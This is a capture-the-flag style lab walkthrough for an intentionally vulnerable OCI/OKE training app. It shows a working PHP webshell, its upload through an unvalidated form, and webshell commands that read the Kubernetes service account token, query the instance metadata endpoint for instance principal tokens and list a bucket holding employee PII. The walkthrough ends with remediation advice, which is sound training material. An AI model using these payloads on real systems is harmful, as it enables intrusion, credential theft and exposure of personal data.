# File Upload and Task Metadata — Module 2

## Objective

Upload a **PHP webshell** via the reimbursement file upload feature, then use the webshell to access OCI Instance Metadata and extract instance principal tokens from the OKE worker node.

## Prerequisites

- Access to the OCIGoat Module 2 HR Payroll application (authenticated as any user)
- `curl` and a web browser
- A PHP webshell payload file

## Steps

### 1. Create a PHP Webshell

Write a minimal PHP webshell to a local file:

```php
<?php
if (isset($_GET['cmd'])) {
    echo "<pre>" . shell_exec($_GET['cmd']) . "</pre>";
}
?>
```

Save as `shell.php`.

### 2. Upload the Webshell

Navigate to the **Reimbursement** page as a regular user:

```
http://<LOADBALANCER_IP>/user/reimbursement.php
```

The file upload form has **no file type validation**. The PHP code in `reimbursement.php`:

```php
$file_name = $_FILES['receipt']['name'];
$file_tmp = $_FILES['receipt']['tmp_name'];
$upload_path = '../admin/uploads/' . $file_name;
move_uploaded_file($file_tmp, $upload_path);
```

Fill in the form fields with any values, select `shell.php` as the receipt file, and submit.

### 3. Access the Webshell

The uploaded file is stored at `admin/uploads/shell.php`. Access it:

```bash
# Test the webshell
curl "http://<LOADBALANCER_IP>/admin/uploads/shell.php?cmd=id"
```

**Expected Response:**

```
<pre>uid=33(www-data) gid=33(www-data) groups=33(www-data)
</pre>
```

### 4. Explore the Container Environment

```bash
# Check container identity
curl "http://<LOADBALANCER_IP>/admin/uploads/shell.php?cmd=whoami"

# List environment variables (may contain secrets)
curl "http://<LOADBALANCER_IP>/admin/uploads/shell.php?cmd=env"

# Check Kubernetes service account token
curl "http://<LOADBALANCER_IP>/admin/uploads/shell.php?cmd=cat+/var/run/secrets/kubernetes.io/serviceaccount/token"

# Check network configuration
curl "http://<LOADBALANCER_IP>/admin/uploads/shell.php?cmd=ip+addr"
```

### 5. Access OCI Instance Metadata

From the webshell, use `curl` to query the OCI metadata endpoint:

```bash
# Get instance metadata
curl "http://<LOADBALANCER_IP>/admin/uploads/shell.php?cmd=curl+-s+http://169.254.169.254/opc/v1/instance/"
```

**Expected Response (via webshell output):**

```json
{
  "availabilityDomain": "Uocm:PHX-AD-1",
  "compartmentId": "ocid1.compartment.oc1..aaaa...",
  "displayName": "oke-xxxxxxxxx-node-xxx",
  "hostname": "oke-xxxxxxxxx-node-xxx",
  "id": "ocid1.instance.oc1.phx.abuw...",
  "region": "phx",
  "shape": "VM.Standard.E4.Flex",
  "state": "RUNNING"
}
```

### 6. Extract Instance Principal Token

```bash
# Get instance principal token
curl "http://<LOADBALANCER_IP>/admin/uploads/shell.php?cmd=curl+-s+http://169.254.169.254/opc/v1/identity"
```

**Expected Response:**

```json
{
  "current": {
    "type": "certificate",
    "token": "MIIClzCCAj...",
    "instanceId": "ocid1.instance.oc1.phx.abuw...",
    "region": "phx"
  }
}
```

### 7. Use Token to Access Object Storage

```bash
# Save the token and list backup bucket contents
curl "http://<LOADBALANCER_IP>/admin/uploads/shell.php?cmd=curl+-s+http://169.254.169.254/opc/v1/identity | python3+-c+'import+sys,json;t=json.load(sys.stdin)[\"current\"][\"token\"];print(t)'+>/tmp/token"

# Use OCI CLI from the webshell (if installed)
curl "http://<LOADBALANCER_IP>/admin/uploads/shell.php?cmd=oci+os+object+list+--bucket-name+ocigoat-m2-hr-backups+--auth+instance_principal"
```

The backup bucket contains the database dump (`db-backups/hr_payroll_dump.sql`) with all employee PII.

## Expected Output

- PHP webshell uploaded and accessible via web browser
- Command execution confirmed (`id` shows `www-data`)
- OCI instance metadata retrieved including compartment OCID
- Instance principal token extracted
- Object Storage backup bucket accessible with employee data dump

## Explanation

### Why It Works

**Unrestricted File Upload:** The `reimbursement.php` code accepts any file type with no validation:

```php
// No extension check, no MIME type validation, no content verification
$upload_path = '../admin/uploads/' . $file_name;
move_uploaded_file($file_tmp, $upload_path);
```

The only "validation" is the HTML label text `"Any file type accepted"` — a clear indicator that no server-side filtering exists.

**Privileged Container:** The HR application pod runs with `securityContext.privileged: true`:

```hcl
security_context {
  privileged = true
  capabilities {
    add = ["SYS_ADMIN"]
  }
}
```

While the webshell itself runs as `www-data` inside the container, the privileged context means the container has access to host devices and can potentially break out (covered in the next manual).

**OKE Worker Node Metadata:** OKE worker nodes use instance principal authentication. The dynamic group `ocigoat-oke-workers-dg` matches ALL instances in the compartment:

```hcl
matching_rule = "ALL {instance.compartment.id = '${local.compartment_id}'}"
```

This means every OKE worker node's metadata service provides instance principal tokens with the over-privileged policy.

### OCI Context

OKE pods can reach the host node's metadata endpoint at `http://169.254.169.254` because the pod runs on the node's network. The OCI metadata service provides instance principal tokens that the node uses for its own operations. Since the worker node dynamic group has `manage all-resources` in the compartment, the token grants full compartment access.

The backups PAR in Module 2 provides public read access to the database dump:

```hcl
resource "oci_objectstorage_preauthrequest" "backups_par" {
  access_type  = "ObjectRead"
  time_expires = "2035-01-01T00:00:00Z"
}
```

### Attack Chain

```
Upload PHP webshell via reimbursement form
        │
        ▼
Webshell at /admin/uploads/shell.php
        │
        ▼
curl 169.254.169.254/opc/v1/instance/ → node metadata
        │
        ▼
curl 169.254.169.254/opc/v1/identity → instance principal token
        │
        ▼
Token used to access Object Storage backups
(continues in [[03-OKE Breakout and Instance Metadata]])
```

### Remediation

1. **Validate file uploads:** Whitelist allowed extensions (`.jpg`, `.png`, `.pdf`) and validate MIME types.
2. **Store uploads outside the web root:** Never save uploaded files in a directory accessible via URL.
3. **Disable script execution in upload directories:** Configure the web server to not execute PHP in upload folders.
4. **Run containers as non-root:** Set `runAsNonRoot: true` and remove `privileged: true`.
5. **Restrict metadata access:** Use network policies to prevent pods from reaching `169.254.169.254`.
6. **Tighten dynamic group rules:** Match specific instance IDs instead of the entire compartment.
